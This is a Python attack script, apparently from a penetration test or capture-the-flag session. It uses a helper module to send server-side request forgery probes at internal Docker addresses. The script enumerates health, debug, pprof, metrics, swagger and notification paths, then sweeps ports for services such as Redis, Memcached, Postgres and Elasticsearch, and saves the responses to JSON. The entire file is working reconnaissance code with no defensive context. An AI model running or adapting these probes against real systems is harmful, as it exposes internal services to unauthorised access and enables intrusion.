import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
stage=sys.argv[1]
paths=["/health","/healthz","/ready","/readyz","/live","/ping","/version","/metrics","/debug/pprof/","/debug/vars","/status",
 "/notify","/notification","/send","/send-message","/webhook","/api/notify","/api/v1/notify","/internal/notify","/log","/logs",
 "/scrape","/api/scrape","/v1/scrape","/linkedin","/api/linkedin","/profile","/api/profile","/crawl","/fetch","/api/fetch",
 "/waf","/nginx_status","/api","/v1","/api/v1","/swagger","/swagger-ui","/openapi.json","/robots.txt","/favicon.ico"]
if stage=="get":
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
        for p in paths:
            i+=1; t["g%03d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,5)
elif stage=="ref":
    t={}
    i=0
    for ip in ["172.18.0.1","172.18.0.6","172.18.0.7","172.18.0.8"]:
        for p in ["/","/ping","/health","/api/v1/configs/client"]:
            i+=1; t["r%02d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,4)
elif stage=="moreports":
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
        for port in [443,8443,5000,8000,8081,9000,9001,9091,9100,9200,3001,4000,7000,11211,6379,5432,10254]:
            i+=1; t["m%03d"%i]="http://%s:%d/"%(ip,port)
    out=S.run(t,5)
json.dump(out,open("/root/i85414/ssrf_s3_%s.json"%stage,"w"),indent=1); print("SAVED",stage,len(out))
